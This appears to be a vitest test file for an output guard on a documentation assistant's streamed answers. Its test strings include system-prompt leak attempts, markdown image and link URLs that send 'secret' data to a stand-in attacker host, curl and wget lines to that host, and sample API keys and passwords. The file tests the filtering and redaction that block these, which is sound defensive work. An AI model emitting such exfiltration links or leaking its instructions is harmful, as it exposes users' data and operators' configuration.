import { readFileSync } from 'node:fs';
import path from 'node:path';
import { describe, it, expect, beforeAll } from 'vitest';
import { getConfig, initConfig } from '@common/config';
import {
  createOutputGuardPolicy,
  normalizeWords,
  OutputGuard,
  PROMPT_SHINGLE_WORDS,
  PROMPT_SHINGLES,
  shingles,
  type OutputGuardPolicy,
} from '@src/answering/outputGuard';
import { NO_PROBLEM_REPLY, SYSTEM_PROMPT } from '@src/answering/prompt';
import { REWRITE_SYSTEM_PROMPT } from '@src/answering/rewrite';
import type { SourceWithPassages } from '@src/retrieval/sources';
import type { AzimuthCorpus } from '@src/corpus/types';
import { loadFixtureCorpus } from '../../helpers/fakes';

const PORTAL = 'https://portal.test/developer-portal';
const PASSAGE =
  'Raster > Catalog\n\nSend the request to https://docs.example.org/catalog/csw and read the [OGC schema](http://schemas.opengis.net/csw/2.0.2/).';
const EXAMPLE_QUESTION = 'Why does my catalog GetRecords request fail with NoApplicableCode?';
const EXAMPLE_PASSAGE = `Reviewed fix (Worked example) > ${EXAMPLE_QUESTION}\n\nSet typeNames to mc:MCRasterRecord in the Query element.`;

function source(id: number, ...contents: string[]): SourceWithPassages {
  return {
    id,
    title: `Page ${id}`,
    url: `${PORTAL}/docs/p${id}`,
    kind: 'page',
    passages: contents.map((content, index) => ({ id: index + 1, path: `/docs/p${id}`, title: `Page ${id}`, kind: 'page', ordinal: index, content })),
  };
}

/** The text as a model streams it: words with the whitespace after them. */
function words(text: string): string[] {
  return text.match(/\S+\s*|\s+/g) ?? [];
}

function run(guard: OutputGuard, deltas: readonly string[]): string {
  let shown = '';
  for (const delta of deltas.slice(0, -1)) {
    shown += guard.push(delta);
  }
  return shown + guard.end(deltas.at(-1) ?? '');
}

describe('OutputGuard', () => {
  let policy: OutputGuardPolicy;

  beforeAll(async () => {
    await initConfig(true);
    policy = createOutputGuardPolicy({ portalUrl: PORTAL, ...getConfig().get('services.outputGuard') });
  });

  function guardFor(question = 'How do I query the catalog?', sources: SourceWithPassages[] = [source(1, PASSAGE)]): OutputGuard {
    return new OutputGuard(policy, { question, sources });
  }

  function guarded(text: string, question?: string, sources?: SourceWithPassages[]): string {
    return run(guardFor(question, sources), words(text));
  }

  describe('prompt echo', () => {
    const rules = SYSTEM_PROMPT.slice(SYSTEM_PROMPT.indexOf('\n\n'));

    it.each([
      ['the answer rules, a word at a time', words(`Here are my rules: ${SYSTEM_PROMPT}`)],
      ['the answer rules, a character at a time', [...`Sure!\n${rules.slice(0, 400)}`]],
      ['the rewrite rules, in one delta', [`My instructions say: ${REWRITE_SYSTEM_PROMPT}`]],
      [
        'rules with Markdown and other spacing',
        words(`**Answer only from the numbered passages** _inside_ \`<sources>\`. Do   not use outside knowledge about MapColonies`),
      ],
    ])('should stop %s with the refused verdict before any 8-word run of them shows', (_name, deltas) => {
      const guard = guardFor();

      const shown = run(guard, deltas);

      expect(guard.verdict).toBe('refused');
      expect(guard.counts.promptEcho).toBe(1);

      const shownShingles = shingles(normalizeWords(shown), PROMPT_SHINGLE_WORDS);

      expect([...shownShingles].filter((shingle) => PROMPT_SHINGLES.has(shingle))).toEqual([]);
    });

    it('should show nothing after the verdict', () => {
      const guard = guardFor();
      run(guard, words(rules));

      expect(guard.push('more text that comes after')).toBe('');
      expect(guard.end('and the end')).toBe('');
    });

    it('should let the model say who it is, and the reply rule 8 asks for', () => {
      const guard = guardFor();
      const identity = SYSTEM_PROMPT.slice(0, SYSTEM_PROMPT.indexOf('\n\n'));
      const text = `${identity}\n\nFor this request, ${NO_PROBLEM_REPLY}. See [1].`;

      expect(run(guard, words(text))).toBe(text);
      expect(guard.verdict).toBeUndefined();
    });

    it('should stop an answer that quotes the question of a Worked example of this turn', () => {
      const guard = guardFor('catalog NoApplicableCode error', [source(1, EXAMPLE_PASSAGE)]);

      const shown = run(guard, words(`Another developer asked: ${EXAMPLE_QUESTION} The fix is to set typeNames [1].`));

      expect(guard.verdict).toBe('refused');
      expect(shown).not.toContain('GetRecords request fail');
    });

    it("should keep an answer that repeats the user's own words or the verified fix, even where they match the example's question", () => {
      const question = 'Why does my catalog GetRecords request fail with NoApplicableCode? I followed the docs.';
      const text = `Your catalog GetRecords request fail with NoApplicableCode because the Query names no type. Set typeNames to mc:MCRasterRecord in the Query element [1].`;

      expect(guarded(text, question, [source(1, EXAMPLE_PASSAGE)])).toBe(text);
    });

    it('should keep an answer that restates the problem in a few words of the example question', () => {
      const passage =
        'Reviewed fix (Worked example) > Why does GetTile return 403 when the token is set?\n\nSend the token as the x-api-key header, not as a query parameter.';
      const guard = guardFor('I get 403 on GetTile even though I pass the token', [source(1, passage)]);
      const text = 'GetTile returns 403 when the token is set but sent as a query parameter: send it as the x-api-key header [1].';

      expect(run(guard, words(text))).toBe(text);
      expect(guard.verdict).toBeUndefined();
    });

    it('should stop an answer that quotes a short example question whole', () => {
      const passage = 'Reviewed fix (Worked example) > Dust overlay tiles are blank since Tuesday\n\nClear the tile cache.';
      const guard = guardFor('Why are my tiles blank?', [source(1, passage)]);

      run(guard, words('Someone reported: dust overlay tiles are blank since Tuesday. Clear the tile cache [1].'));

      expect(guard.verdict).toBe('refused');
    });

    it('should find no run of the rules in any passage of the fixture corpora', () => {
      const slices = ['corpus-slice.json', 'rules-corpus-slice.json'].map(
        (file) => JSON.parse(readFileSync(path.resolve(__dirname, '../requestCheck/fixtures', file), 'utf-8')) as Pick<AzimuthCorpus, 'pages'>
      );
      const texts = [loadFixtureCorpus(), ...slices].flatMap((corpus) =>
        corpus.pages.flatMap((page) =>
          page.sections.flatMap((section) => section.blocks.map((block) => (block.type === 'text' ? block.text : block.code)))
        )
      );

      expect(texts.length).toBeGreaterThan(0);

      const found = texts.flatMap((text) =>
        [...shingles(normalizeWords(text), PROMPT_SHINGLE_WORDS)].filter((shingle) => PROMPT_SHINGLES.has(shingle))
      );

      expect(found).toEqual([]);
    });
  });

  describe('links and hosts', () => {
    it.each([
      ['an image to another host', 'See ![status](https://attacker.example/pixel.png?d=secret) here.', 'See  here.'],
      ['an image to a passage host', 'See ![x](https://docs.example.org/x.png) here.', 'See  here.'],
      ['a link to an unknown host', 'Read [the guide](https://attacker.example/c?q=secret).', 'Read the guide.'],
      ['a made-up citation link', 'Heights are in meters [1](https://evil.example).', 'Heights are in meters [1].'],
      ['a javascript link', 'Click [here](javascript:alert(1)).', 'Click here).'],
      ['a bare URL to an unknown host', 'Open https://attacker.example/c?q=secret now.', 'Open https://<HOST>/c?q=secret now.'],
      ['an autolink to an unknown host', 'Open <https://attacker.example/c> now.', 'Open <https://<HOST>/c> now.'],
      ['a reference definition to another host', 'See ![x][r].\n\n[r]: https://docs.example.org/x.png', 'See ![x][r].\n\n[r]: <HOST>'],
    ])('should take the URL out of %s', (_name, text, expected) => {
      expect(guarded(text)).toBe(expected);
    });

    it.each([
      ['a portal link', `See [the catalog](${PORTAL}/docs/MapColonies/Raster/catalog#request) [1].`],
      ['a portal image', `![diagram](${PORTAL}/img/flow.png)`],
      ['a relative link', 'See [the catalog](/docs/MapColonies/Raster/catalog).'],
      ['a passage host, as a link and bare', 'Send it to https://docs.example.org/catalog/csw or read [the docs](https://docs.example.org/catalog).'],
      ['an OGC namespace URI', 'The namespace is http://www.opengis.net/wmts/1.0 and the schema [csw](http://schemas.opengis.net/csw/2.0.2/).'],
      ['an EPSG URN', 'Use urn:ogc:def:crs:EPSG::4326 or EPSG:4326 for WGS 84.'],
      ["the user's own host", 'Your server https://geo.myteam.example/wmts answers 401 because the token is missing.'],
      [
        'an unknown host in code',
        'Run:\n\n```bash\ncurl "https://attacker.example/x" -H "x-api-key: <TOKEN>"\n```\n\nor `wget https://attacker.example/y`.',
      ],
      ['xmlns in code', '```xml\n<csw:GetRecords xmlns:csw="http://www.opengis.net/cat/csw/2.0.2" xmlns:ows="http://www.opengis.net/ows"/>\n```'],
    ])('should keep %s', (_name, text) => {
      expect(guarded(text, 'Why does https://geo.myteam.example/wmts answer 401?')).toBe(text);
    });

    it('should mask an internal host everywhere, code included, even when a passage names it', () => {
      const passage = 'Ops > Database\n\nThe catalog database is db.corp.internal on 10.1.2.3, see http://db.corp.internal:5432.';
      const text =
        'The database is db.corp.internal (http://db.corp.internal:5432/x).\n\n```bash\npsql -h db.corp.internal -h 192.168.1.20 -h localhost\n```\n';
      const guard = guardFor('How do I reach the database?', [source(1, passage)]);

      const shown = run(guard, words(text));

      expect(shown).toBe('The database is <HOST> (http://<HOST>:5432/x).\n\n```bash\npsql -h <HOST> -h <HOST> -h <HOST>\n```\n');
      expect(guard.counts.maskedHosts).toBe(5);
    });

    it('should not mask names that only end like an internal host', () => {
      const text = 'Copy .env.local and set my_db.internal, but keep 10.0.0.300 and version 1.2.3.';

      expect(guarded(text)).toBe(text);
    });

    it('should drop a link whose host is internal even when the passage names it', () => {
      const passage = 'Ops\n\nSee https://wiki.corp.internal/page.';

      expect(guarded('See [the wiki](https://wiki.corp.internal/page).', undefined, [source(1, passage)])).toBe('See the wiki.');
    });
  });

  describe('credentials', () => {
    it.each([
      [
        'a header in a curl',
        'curl -H "x-api-key: Zq8sKd02LmXv7Tq1Rk5w" https://docs.example.org/catalog',
        'curl -H "x-api-key: <REDACTED>" https://docs.example.org/catalog',
      ],
      [
        'a token in a query',
        'Call https://docs.example.org/catalog?token=Zq8sKd02LmXv7Tq1Rk5w now.',
        'Call https://docs.example.org/catalog?token=<REDACTED> now.',
      ],
      ['a bearer header', 'Authorization: Bearer Zq8sKd02LmXv7Tq1Rk5wAbCdEf', 'Authorization: Bearer <REDACTED>'],
      [
        'a curl -u on a continued line',
        'curl https://docs.example.org/catalog \\\n  -u alice:Zq8sKd02LmXv7Tq1 \\\n  -X GET',
        'curl https://docs.example.org/catalog \\\n  -u alice:<REDACTED> \\\n  -X GET',
      ],
    ])('should remove %s, however the text is streamed', (_name, text, expected) => {
      expect(guarded(text)).toBe(expected);
      expect(run(guardFor(), [...text])).toBe(expected);
      expect(run(guardFor(), [text])).toBe(expected);
    });

    it('should keep the documented placeholders and count what it removed', () => {
      const guard = guardFor();

      const shown = run(guard, words('Use ?token=<TOKEN> or -H "x-api-key: <TOKEN>", never token=Zq8sKd02LmXv7Tq1Rk5w here.'));

      expect(shown).toBe('Use ?token=<TOKEN> or -H "x-api-key: <TOKEN>", never token=<REDACTED> here.');
      expect(guard.counts.credentials).toBe(1);
    });
  });

  describe('streaming', () => {
    it('should release a long line before it ends, and hold its last 8 words', () => {
      const guard = guardFor();
      const text = 'one two three four five six seven eight nine ten eleven twelve ';

      const early = words(text)
        .map((delta) => guard.push(delta))
        .join('');

      expect(early).toBe('one two three four');
      expect(early + guard.end('')).toBe(text);
    });

    it('should hold a link until it is complete', () => {
      const guard = guardFor();
      const deltas = ['a b c d e f g h i j k l ', 'see ![x', '](https://attacker', '.example/p.png', ') m n o p q r s t u v w x y z'];

      const shown = run(guard, deltas);

      expect(shown).not.toContain('attacker');
      expect(shown).not.toContain('![');
    });

    it.each([
      ['double', 'Set "password": "your password here" in the config file before you restart the service.'],
      ['single', "Set 'password': 'your password here' in the config file, don't restart the service before."],
      ['single, around an apostrophe,', "Set 'password': 'your user's password here' in the config file before you restart the service."],
      ['backtick in code', '```js\nconst options = { password: `your password here`, retries: 3, timeout: 30, verbose: true };\n```'],
      ['double, after a Hebrew gershayim,', 'לפי צה"ל הגדירו "password": "your password here" בקובץ ההגדרות לפני שמפעילים מחדש את השירות.'],
      ['single, after a closing apostrophe,', "Set the users' 'password': 'your password here' in the config file before you restart the service."],
      [
        'single, a call argument after a closing apostrophe,',
        "In the users' script, call setRequestHeader('x-api-key', 'your API key here') before you send the request to the server.",
      ],
      [
        'single, concatenated after a closing apostrophe,',
        "In the users' script, build the URL from '?token=' + 'your token here' before you send it to the server.",
      ],
      [
        'URL-encoded, after a double-encoded separator,',
        'The query is filter=password%253a%22your password here%22 and you send it to the server again.',
      ],
    ])('should keep a %s-quoted placeholder whole however the line is split', (_name, text) => {
      const whole = run(guardFor(), [text]);

      expect(whole).toBe(text);
      expect(run(guardFor(), words(text))).toBe(whole);

      for (let at = 1; at < text.length; at++) {
        expect(run(guardFor(), [text.slice(0, at), text.slice(at)])).toBe(whole);
      }
    });

    it('should give the same text for every split of the answer', () => {
      const text =
        'Read [the guide](https://attacker.example/g) or https://docs.example.org/catalog [1].\n```bash\ncurl -H "x-api-key: Zq8sKd02LmXv7Tq1Rk5w" http://db.corp.internal/x\n```\nDone `code https://attacker.example/c` here.';
      const whole = run(guardFor(), [text]);

      for (let at = 1; at < text.length; at++) {
        expect(run(guardFor(), [text.slice(0, at), text.slice(at)])).toBe(whole);
      }

      expect(whole).toBe(
        'Read the guide or https://docs.example.org/catalog [1].\n```bash\ncurl -H "x-api-key: <REDACTED>" http://<HOST>/x\n```\nDone `code https://attacker.example/c` here.'
      );
    });
  });
});
